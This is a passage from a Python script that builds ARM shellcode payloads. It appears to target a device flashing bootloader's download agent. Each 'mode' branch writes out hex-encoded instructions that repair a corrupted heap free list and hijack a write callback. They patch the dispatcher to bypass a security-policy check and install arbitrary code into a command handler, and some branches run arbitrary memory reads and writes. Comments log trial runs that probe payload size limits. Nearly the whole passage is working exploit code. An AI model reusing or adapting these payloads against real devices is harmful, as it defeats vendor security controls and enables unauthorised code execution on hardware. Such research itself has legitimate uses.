        ]
    elif mode == "patchcpy8":
        # 16 ins = 64 B + 12 B header = 76 B payload (round 3).
        # Decode the 120-char hex text IN PLACE at 0x400023c8 (copied there by
        # patchcpy7) into the 60 B handler body: dst lags src so the in-place
        # loop is safe.  [sb+4] = REAL_WRITE, r7 = 0, bx lr (0x4000a688).
        lits = []
        code = [
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       src (hex text)
            0xE1A01000,                           # mov r1, r0             dst = same
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1      hi char
            0xE4D0C001,                           # ldrb ip, [r0], #1      lo char
            0xE18C3203,                           # orr r3, ip, r3, lsl #4
            0xE2433D11,                           # sub r3, r3, #0x440     ('A' bias)
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF8,                           # bne loop
            0xE3A07000,                           # mov r7, #0             loop stays 1
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy9":
        # 15 ins + 2 literals = 68 B + 12 B header = 80 B payload (round 2).
        # repair + r7 = 0 + [sb+4] = REAL_WRITE + memcpy(0x400023c8,
        # [0x4006ca74], 0x78) as a tail call (memcpy returns to LR =
        # 0x4000a688).  Same as patchcpy7 but WITH the free-list repair.
        lits = [0x40009AF0, 0x4004A700]
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE3A07000,                           # mov r7, #0             loop stays 1
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       dst
            0xE30C1A74,                           # movw r1, #0xca74
            0xE3441006,                           # movt r1, #0x4006       &hostinfo ptr
            0xE5911000,                           # ldr r1, [r1]           src
            0xE3A02078,                           # mov r2, #0x78          120 hex chars
            0xE59FC008,                           # ldr ip, [pc, #8]       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]
            0xE59FC004,                           # ldr ip, [pc, #4]       memcpy
            0xE12FFF1C,                           # bx ip                  tail call
        ]
    elif mode == "patchcpy10":
        # 20 ins = 80 B + 12 B header = 92 B payload (round 3).
        # repair + in-place hex decode at 0x400023c8 + r7 = 0 +
        # [sb+4] = REAL_WRITE + bx lr.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       src (hex text)
            0xE1A01000,                           # mov r1, r0             dst = same
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1
            0xE4D0C001,                           # ldrb ip, [r0], #1
            0xE18C3203,                           # orr r3, ip, r3, lsl #4
            0xE2433D11,                           # sub r3, r3, #0x440
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF8,                           # bne loop
            0xE3A07000,                           # mov r7, #0
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy11":
        # 13 ins = 52 B + 12 B header = 64 B payload (the full window).
        # repair + patch the dispatcher's flag store at 0x4000a860
        # (`strne r0, [r1]` -> nop 0xE1A00000): the loop flag is never set
        # to 3, so the dispatcher stays alive even though the SET-FLASH-POLICY
        # handler returned 0xc0010001 (SLA wall) - no r7 trick needed.
        # [sb+4] = REAL_WRITE, bx lr -> 0x4000a688 (the CMD:END write is
        # dropped, like the register stub).
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30A3860,                           # movw r3, #0xa860
            0xE3443000,                           # movt r3, #0x4000       0x4000a860
            0xE300C000,                           # movw ip, #0
            0xE34EC1A0,                           # movt ip, #0xe1a0       0xE1A00000 nop
            0xE583C000,                           # str ip, [r3]           patch flag store
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy12":
        # 15 ins = 60 B + 12 B header = 72 B payload (round 3, after patchcpy11
        # patched the flag store): in-place hex decode at 0x400023c8 +
        # [sb+4] = REAL_WRITE + bx lr.  No repair (round 2 repaired; the
        # round-3 hijack re-corrupts, so the CMD:CUSTOM parse may still hit
        # it - watch).
        lits = []
        code = [
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       src (hex text)
            0xE1A01000,                           # mov r1, r0             dst = same
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1
            0xE4D0C001,                           # ldrb ip, [r0], #1
            0xE18C3203,                           # orr r3, ip, r3, lsl #4
            0xE2433D11,                           # sub r3, r3, #0x440
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF8,                           # bne loop
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy13":
        # 12 ins + 1 literal = 52 B + 12 B header = 64 B payload (round 3).
        # STICKY repair + memcpy tail call: repair, then memcpy(0x400023c8,
        # [0x4006ca74], 0x78) via bx ip (memcpy returns to LR = 0x4000a688).
        # No [sb+4] restore: the callback stays C, so every later write
        # re-enters the stub (repair is idempotent while H[0] == C, the memcpy
        # is idempotent) - but the writes are swallowed (the frame is not
        # sent).  Use only if the harness tolerates the missing frames.
        lits = [0x4004A700]
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       dst
            0xE30C1A74,                           # movw r1, #0xca74
            0xE3441006,                           # movt r1, #0x4006       &hostinfo ptr
            0xE5911000,                           # ldr r1, [r1]           src
            0xE3A02078,                           # mov r2, #0x78          120 hex chars
            0xE59FC000,                           # ldr ip, [pc, #0]       memcpy literal
            0xE12FFF1C,                           # bx ip                  tail call
        ]
    elif mode == "patchcpy14":
        # 14 ins = 56 B + 12 B header = 68 B payload (round 3).
        # repair + store C at [H+0x3c] = 0x4006751c + patch the dispatcher's
        # `ldr r2, [r4, #0x10]` (0x4000a5e4) to `ldr r2, [r6, #0x48]`
        # (0xE5962048: r6 = 0x400674d4, +0x48 = 0x4006751c) -> the handler
        # call jumps to C (the payload itself).  [sb+4] = REAL_WRITE, bx lr.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE583C03C,                           # str ip, [r3, #0x3c]    [0x4006751c] = C
            0xE30A35E4,                           # movw r3, #0xa5e4
            0xE3443000,                           # movt r3, #0x4000       0x4000a5e4
            0xE302C048,                           # movw ip, #0x2048
            0xE34EC596,                           # movt ip, #0xe596       0xE5962048
            0xE583C000,                           # str ip, [r3]           patch the handler load
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy15":
        # 13 ins = 52 B + 12 B header = 64 B payload (round 3, the full window).
        # repair + patch the dispatcher's handler load `ldr r2, [r4, #0x10]`
        # (0x4000a5e4) to `ldr r2, [r6, #0xc]` (0xE596200C -> [0x400674e0] = H[0]
        # = C after the repair) -> the handler call jumps to C, the payload
        # itself.  [sb+4] = REAL_WRITE, bx lr.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30A35E4,                           # movw r3, #0xa5e4
            0xE3443000,                           # movt r3, #0x4000       0x4000a5e4
            0xE302C00C,                           # movw ip, #0x200c
            0xE34EC596,                           # movt ip, #0xe596       0xE596200C
            0xE583C000,                           # str ip, [r3]           patch handler load
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy16":
        # SIZE PROBE: patchcpy11 (13 words, 64 B, proven) + 1 nop word padding
        # = 14 words = 68 B payload, to tell whether 68 B itself dies or
        # whether run 51's patchcpy14 died from its store into 0x4006751c.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]
            0xE30A3860,                           # movw r3, #0xa860
            0xE3443000,                           # movt r3, #0x4000
            0xE300C000,                           # movw ip, #0
            0xE34EC1A0,                           # movt ip, #0xe1a0
            0xE583C000,                           # str ip, [r3]  (flag store -> nop)
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000
            0xE589C004,                           # str ip, [sb, #4]
            0xE12FFF1E,                           # bx lr
            0xE1A00000,                           # nop padding (never reached)
        ]
    elif mode == "patchcpy17":
        # 13 ins = 52 B + 12 B header = 64 B payload (round 3).
        # repair + patch the dispatcher's handler load `ldr r2, [r4, #0x10]`
        # (0x4000a5e4) to `ldr r2, [r6, #0x10]` (0xE5962010 -> [H+4] = H[1] = C
        # right after the repair).  Tests whether the parse's malloc keeps
        # H[1] = C.  [sb+4] = REAL_WRITE, bx lr.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30A35E4,                           # movw r3, #0xa5e4
            0xE3443000,                           # movt r3, #0x4000       0x4000a5e4
            0xE302C010,                           # movw ip, #0x2010
            0xE34EC596,                           # movt ip, #0xe596       0xE5962010
            0xE583C000,                           # str ip, [r3]           patch handler load
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy18":
        # 15 ins = 60 B + 12 B header = 72 B payload (round 3).
        # repair + store C at [cmd_buf + 0xff0] (cmd buffer ptr = [r6];
        # 32 MB buffer, far from the XML) + patch the handler load 0x4000a5e4
        # from `ldr r2, [r4, #0x10]` to `ldr r2, [r1, #0xff0]` (0xE5912FF0;
        # r1 = the cmd buffer ptr at the handler call) + restore + bx lr.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE5963000,                           # ldr r3, [r6]           cmd buffer ptr
            0xE583CFF0,                           # str ip, [r3, #0xff0]   [cmd_buf+0xff0] = C
            0xE30A35E4,                           # movw r3, #0xa5e4
            0xE3443000,                           # movt r3, #0x4000       0x4000a5e4
            0xE302CFF0,                           # movw ip, #0x2ff0
            0xE34EC591,                           # movt ip, #0xe591       0xE5912FF0
            0xE583C000,                           # str ip, [r3]           patch handler load
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy19":
        # 14 ins = 56 B + 12 B header = 68 B payload (round 3; 68 is the limit).
        # repair + store C at [H+0x720] = 0x40067c00 (past the last globals the
        # decompiles reference, 0x400678b4) + patch the handler load
        # 0x4000a5e4 to `ldr r2, [r6, #0x72c]` (0xE596272C, r6 = 0x400674d4 ->
        # 0x40067c00) + restore + bx lr.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE583C720,                           # str ip, [r3, #0x720]   [0x40067c00] = C
            0xE30A35E4,                           # movw r3, #0xa5e4
            0xE3443000,                           # movt r3, #0x4000       0x4000a5e4
            0xE302C72C,                           # movw ip, #0x272c
            0xE34EC596,                           # movt ip, #0xe596       0xE596272C
            0xE583C000,                           # str ip, [r3]           patch handler load
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy20":
        # 14 ins = 56 B + 12 B header = 68 B payload (round 3; the limit).
        # repair + store C at [r0 + 0xff0] where r0 = the dispatcher's cmd
        # buffer pointer at the CMD:END write call (the 32 MB calloc buffer,
        # far above the XML) + patch the handler load 0x4000a5e4 to
        # `ldr r2, [r1, #0xff0]` (0xE5912FF0; r1 = [r6] = the same cmd buffer
        # pointer at the handler call) + restore + bx lr.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE580CFF0,                           # str ip, [r0, #0xff0]   [cmd_buf+0xff0] = C
            0xE30A35E4,                           # movw r3, #0xa5e4
            0xE3443000,                           # movt r3, #0x4000       0x4000a5e4
            0xE302CFF0,                           # movw ip, #0x2ff0
            0xE34EC591,                           # movt ip, #0xe591       0xE5912FF0
            0xE583C000,                           # str ip, [r3]           patch handler load
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy21":
        # 14 ins = 56 B + 12 B header = 68 B payload (round 3 probe).
        # patchcpy11 (13 words, proven) + the cmd-buffer store
        # `str ip, [r0, #0xff0]`: isolates whether the store alone breaks the
        # loop (no handler patch in this one).
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]
            0xE580CFF0,                           # str ip, [r0, #0xff0]   probe store
            0xE30A3860,                           # movw r3, #0xa860
            0xE3443000,                           # movt r3, #0x4000
            0xE300C000,                           # movw ip, #0
            0xE34EC1A0,                           # movt ip, #0xe1a0
            0xE583C000,                           # str ip, [r3]  (flag store -> nop)
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000
            0xE589C004,                           # str ip, [sb, #4]
            0xE12FFF1E,                           # bx lr
        ]
    elif mode == "patchcpy22":
        # 14 ins = 56 B + 12 B header = 68 B payload (round 3 probe).
        # patchcpy11 + `str ip, [ip, #0xc]` (writes C at C+0xc: inside the
        # payload chunk, the word the hijack zeroed) - tests a store whose
        # address is payload-based (no r0 assumption).
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]
            0xE58CC00C,                           # str ip, [ip, #0xc]   probe store
            0xE30A3860,                           # movw r3, #0xa860
            0xE3443000,                           # movt r3, #0x4000
            0xE300C000,                           # movw ip, #0
            0xE34EC1A0,                           # movt ip, #0xe1a0
            0xE583C000,                           # str ip, [r3]  (flag store -> nop)
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000
            0xE589C004,                           # str ip, [sb, #4]
            0xE12FFF1E,                           # bx lr
        ]
    elif mode == "patchcpy23":
        # 14 ins = 56 B + 12 B header = 68 B payload (round 3 probe).
        # patchcpy11 + a LOAD `ldr r3, [ip, #0xc]` instead of a store: tells
        # whether the 14-word layout or the write itself breaks round 3.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]
            0xE59C300C,                           # ldr r3, [ip, #0xc]   probe load
            0xE30A3860,                           # movw r3, #0xa860
            0xE3443000,                           # movt r3, #0x4000
            0xE300C000,                           # movw ip, #0
            0xE34EC1A0,                           # movt ip, #0xe1a0
            0xE583C000,                           # str ip, [r3]  (flag store -> nop)
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000
            0xE589C004,                           # str ip, [sb, #4]
            0xE12FFF1E,                           # bx lr
        ]
    elif mode == "patchcpy24":
        # 14 ins = 56 B + 12 B header = 68 B payload (round 3).
        # Decode the 120-char hex hostinfo ([0x4006ca74]) into the STOCK
        # SET-HOST-INFO handler body at 0x400023c8 (the handler entry
        # 0x400023c0 runs its stock prologue then falls into this body) + bx lr.
        # No repair/restore (13-word job, 14 with the return).
        lits = []
        code = [
            0xE30C0A74,                           # movw r0, #0xca74
            0xE3440006,                           # movt r0, #0x4006       &hostinfo ptr
            0xE5900000,                           # ldr r0, [r0]           src (hex text)
            0xE30213C8,                           # movw r1, #0x23c8
            0xE3441000,                           # movt r1, #0x4000       dst (handler body)
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1      hi char
            0xE4D0C001,                           # ldrb ip, [r0], #1      lo char
            0xE18C3203,                           # orr r3, ip, r3, lsl #4
            0xE2433D11,                           # sub r3, r3, #0x440
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF8,                           # bne loop
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy25":
        # 13 ins = 52 B + 12 B header = 64 B payload (round 3; 13 executed = ok).
        # Decode the hex hostinfo IN PLACE at the hostinfo buffer ([0x4006ca74],
        # a live allocation) into the 60 B handler body: hex mapping is
        # 'A'+high nibble / '@'+low nibble -> byte = (c0<<4) + c1 - 0x450
        # (ADD, not ORR: the ORR overlaps bits; round trip checked in Python).
        lits = []
        code = [
            0xE30C0A74,                           # movw r0, #0xca74
            0xE3440006,                           # movt r0, #0x4006       &hostinfo ptr
            0xE5900000,                           # ldr r0, [r0]           r0 = buffer
            0xE1A01000,                           # mov r1, r0             dst = same
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1      hi char ('A'+h)
            0xE4D0C001,                           # ldrb ip, [r0], #1      lo char ('@'+l)
            0xE083320C,                           # add r3, r3, ip, lsl #4
            0xE2433E45,                           # sub r3, r3, #0x450
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF8,                           # bne loop (word 5)
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy26":
        # 14 ins = 56 B + 12 B header = 68 B payload (round 3).
        # Correct decode of the hex hostinfo ([0x4006ca74], 'A'+h / '@'+l
        # mapping -> byte = (c0<<4)+c1-0x450) into the stock SET-HOST-INFO
        # body at 0x400023c8 + bx lr.  No repair/restore (tests R1 at 14
        # executed words with the corrected bias).
        lits = []
        code = [
            0xE30C0A74,                           # movw r0, #0xca74
            0xE3440006,                           # movt r0, #0x4006       &hostinfo ptr
            0xE5900000,                           # ldr r0, [r0]           src (hex text)
            0xE30213C8,                           # movw r1, #0x23c8
            0xE3441000,                           # movt r1, #0x4000       dst (handler body)
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1      hi char ('A'+h)
            0xE4D0C001,                           # ldrb ip, [r0], #1      lo char ('@'+l)
            0xE083320C,                           # add r3, r3, ip, lsl #4
            0xE2433E45,                           # sub r3, r3, #0x450
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF8,                           # bne loop (word 6)
            0xE12FFF1E,                           # bx lr                  -> 0x4000a688
        ]
    elif mode == "patchcpy27":
        # 14 executed words = 56 B + 12 B header = 68 B payload (round 3 probe).
        # repair + six `mov r2,r2` fillers + restore + bx lr: separates R1
        # (<=13 executed words) from R2 (restore needed): if this lives, R1 is
        # not a word count.
        lits = []
        code = [
            0xE286300C, 0xE593C000, 0xE583C004, 0xE58C3000,
            0xE1A02002, 0xE1A02002, 0xE1A02002,
            0xE1A02002, 0xE1A02002, 0xE1A02002,
            0xE309CAF0, 0xE344C000, 0xE589C004,
            0xE12FFF1E,
        ]
    elif mode == "patchcpy28":
        # 11 executed words + 3 literals + the 60 B handler body = 112 B code
        # region -> 128 B payload.  The handler body (handler_x.bin, 60 B) is
        # carried INSIDE the hijack payload (raw bytes, after the literal
        # pool) and installed with the DA's own memcpy (0x4004a700) as a tail
        # call (memcpy returns to LR = 0x4000a688, the dispatcher's read
        # after the dropped CMD:END write).  No hex decode and no hostinfo
        # text needed: the payload is read into the free heap at the 0xC
        # chunk's user pointer (R), so the body sits at R + 12 + 4*11 + 4*3.
        # The src is PC-relative (`add r1, pc, #imm`), so the payload's
        # address does not matter.
        #   repair (4) + restore [sb+4] (2) + memcpy args (3) + bx ip (1) = 10
        #   executed words (+ nothing after the tail call).
        lits = [REAL_WRITE, 0x400023C8, 0x4004A700]
        l_real, l_dst, l_cpy = entry + 44, entry + 48, entry + 52
        l_body = entry + 56
        code = [
            0xE286300C,                           # add r3, r6, #0xc        r3 = H
            0xE593C000,                           # ldr ip, [r3]            ip = C = H[0]
            0xE583C004,                           # str ip, [r3, #4]        H[1] = C
            0xE58C3000,                           # str r3, [ip]            C[0] = H
            ldr_lit(12, entry + 16, l_real),      # ldr ip, [pc, #0x14]     REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore write cb
            ldr_lit(0, entry + 24, l_dst),        # ldr r0, [pc, #0x10]     dst 0x400023c8
            add_pc(1, entry + 28, l_body),        # add r1, pc, #0x14       &body
            0xE3A0203C,                           # mov r2, #0x3c           60 B
            ldr_lit(12, entry + 36, l_cpy),       # ldr ip, [pc, #0x08]     memcpy
            0xE12FFF1C,                           # bx ip                   tail call
        ]
    elif mode == "patchcpy29m":
        # 64 B patchcpy29: the 4-byte word is built with movw/movt instead of
        # a literal at payload[0x40] (3es showed payload[0x40] is clobbered
        # to 0x402fd184 at stub time; the dst literal at 0x3c is fine).
        # 11 code + 2 lits = 13 words = 64 B.
        lits = [REAL_WRITE, DST29]
        l_real, l_dst = entry + 44, entry + 48
        code = [
            0xE286300C,                           # add r3, r6, #0xc        r3 = H
            0xE593C000,                           # ldr ip, [r3]            ip = C
            0xE583C004,                           # str ip, [r3, #4]        H[1] = C
            0xE58C3000,                           # str r3, [ip]            C[0] = H
            ldr_lit(12, entry + 16, l_real),      # ldr ip, =REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore write cb
            ldr_lit(0, entry + 24, l_dst),        # ldr r0, =dst
            0xE3000000 | (((DATA29 >> 12) & 0xF) << 16) | (2 << 12) | (DATA29 & 0xFFF),   # movw r2, lo
            0xE3400000 | ((((DATA29 >> 16) >> 12) & 0xF) << 16) | (2 << 12) | ((DATA29 >> 16) & 0xFFF),  # movt r2, hi
            0xE8800004,                           # stmia r0, {r2}          [dst] = r2
            0xE12FFF1E,                           # bx lr                   -> 0x4000a688
        ]
    elif mode == "readback2":
        # 64 B readback: add r1, pc / ldmia r1, {r0, r2, ip} loads all three
        # constants [dst, src, REAL_WRITE] from payload 0x34/0x38/0x3c, then
        # ldr r2,[src]; strb r2,[dst]; restore [sb+4]; bx lr.  10 code + 3 lits.
        # (--word = dst address, --dst = src address, as in readback.)
        lits = [DATA29, DST29, REAL_WRITE]
        l_pool = entry + 40
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]            repair
            add_pc(1, entry + 16, l_pool),        # add r1, pc, #imm        r1 = &pool
            0xE8911005,                           # ldmia r1, {r0, r2, ip}  r0=dst r2=src ip=REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore write cb
            0xE5922000,                           # ldr r2, [r2]            r2 = *src
            0xE5C02000,                           # strb r2, [r0]           *dst = r2 & 0xff
            0xE12FFF1E,                           # bx lr                   -> 0x4000a688
        ]
    elif mode == "readback":
        # 68 B probe: load the word at --dst and store it at --word (both
        # addresses are literals) + repair + restore + bx lr.  Used to verify
        # that a patchcpy29 write landed: point --word at a byte of a string
        # the host sees in the next frame (e.g. the CMD:START xml 0x4004e562).
        lits = [REAL_WRITE, DST29, DATA29]
        l_real, l_src, l_dst = entry + 44, entry + 48, entry + 52
        code = [
            0xE286300C,                           # add r3, r6, #0xc        r3 = H
            0xE593C000,                           # ldr ip, [r3]            ip = C
            0xE583C004,                           # str ip, [r3, #4]        H[1] = C
            0xE58C3000,                           # str r3, [ip]            C[0] = H
            ldr_lit(12, entry + 16, l_real),      # ldr ip, =REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore write cb
            ldr_lit(12, entry + 24, l_src),       # ldr ip, =src addr
            ldr_lit(0, entry + 28, l_dst),        # ldr r0, =dst addr
            0xE59C2000,                           # ldr r2, [ip]            r2 = *src
            0xE5C02000,                           # strb r2, [r0]           *dst = r2 & 0xff
            0xE12FFF1E,                           # bx lr                   -> 0x4000a688
        ]
    elif mode in ("callusb", "calllog"):
        # direct call probes for the DA2 log channel (3eq):
        #   callusb: tail-call FUN_4002e67c(text, 3), the USB type-2 Message
        #            sender (bypasses the [0x4006ca98] flags and the level)
        #   calllog: tail-call FUN_40008fc8(text), the log output dispatcher
        #            that reads [0x4006ca98] (bit0 UART / bit1 USB)
        # repair + [sb+4] = REAL_WRITE, then load the args and tail-call with
        # bx ip (lr is still 0x4000a688 -> the callee returns to the dispatcher).
        # callusb: 10 code + 3 lits = 16 words = 64 B; calllog: 9 + 3 = 60 B.
        fn = 0x4002E67C if mode == "callusb" else 0x40008FC8
        lits = [REAL_WRITE, 0x4004E819, fn]      # 0x4004e819 = "ERR\0"
        n_code = 10 if mode == "callusb" else 9
        l_real = entry + 4 * n_code
        l_txt = l_real + 4
        l_fn = l_txt + 4
        code = [
            0xE286300C,                           # add r3, r6, #0xc        r3 = H
            0xE593C000,                           # ldr ip, [r3]            ip = C
            0xE583C004,                           # str ip, [r3, #4]        H[1] = C
            0xE58C3000,                           # str r3, [ip]            C[0] = H
            ldr_lit(12, entry + 16, l_real),      # ldr ip, =REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore write cb
            ldr_lit(0, entry + 24, l_txt),        # ldr r0, =text
        ]
        if mode == "callusb":
            code += [
                0xE3A01003,                       # mov r1, #3              len
                ldr_lit(12, entry + 32, l_fn),    # ldr ip, =FUN_4002e67c
            ]
        else:
            code += [
                ldr_lit(12, entry + 28, l_fn),    # ldr ip, =FUN_40008fc8
            ]
        code += [
            0xE12FFF1C,                           # bx ip                   tail-call
        ]
    elif mode == "patchcpy29":
        # 68 B payload (the proven window): repair + restore + copy ONE word
        # (4 B) from the payload into the handler body at `dst`.
        #   code (11) : repair 4, [sb+4] = REAL_WRITE (2), ldr r0 = dst (1),
        #               add r1, pc, #imm (1), ldmia r1,{r2} (1), stmia r0,{r2}
        #               (1), bx lr (1)
        #   literals (2): REAL_WRITE, dst
        #   data (1)  : the word to write
        # 3 + 11 + 2 + 1 = 17 words = 68 B.  10 executed code words (<= 13).
        # One round per 4 bytes of the handler body (15 rounds for 60 B).
        lits = [REAL_WRITE, DST29]
        l_real, l_dst = entry + 44, entry + 48
        l_data = entry + 52
        code = [
            0xE286300C,                           # add r3, r6, #0xc        r3 = H
            0xE593C000,                           # ldr ip, [r3]            ip = C = H[0]
            0xE583C004,                           # str ip, [r3, #4]        H[1] = C
            0xE58C3000,                           # str r3, [ip]            C[0] = H
            ldr_lit(12, entry + 16, l_real),      # ldr ip, [pc, #0x14]     REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore write cb
            ldr_lit(0, entry + 24, l_dst),        # ldr r0, [pc, #0x10]     dst
            add_pc(1, entry + 28, l_data),        # add r1, pc, #0x10       &data
            0xE8910004,                           # ldmia r1, {r2}          r2 = the word
            0xE8800004,                           # stmia r0, {r2}          [dst] = r2
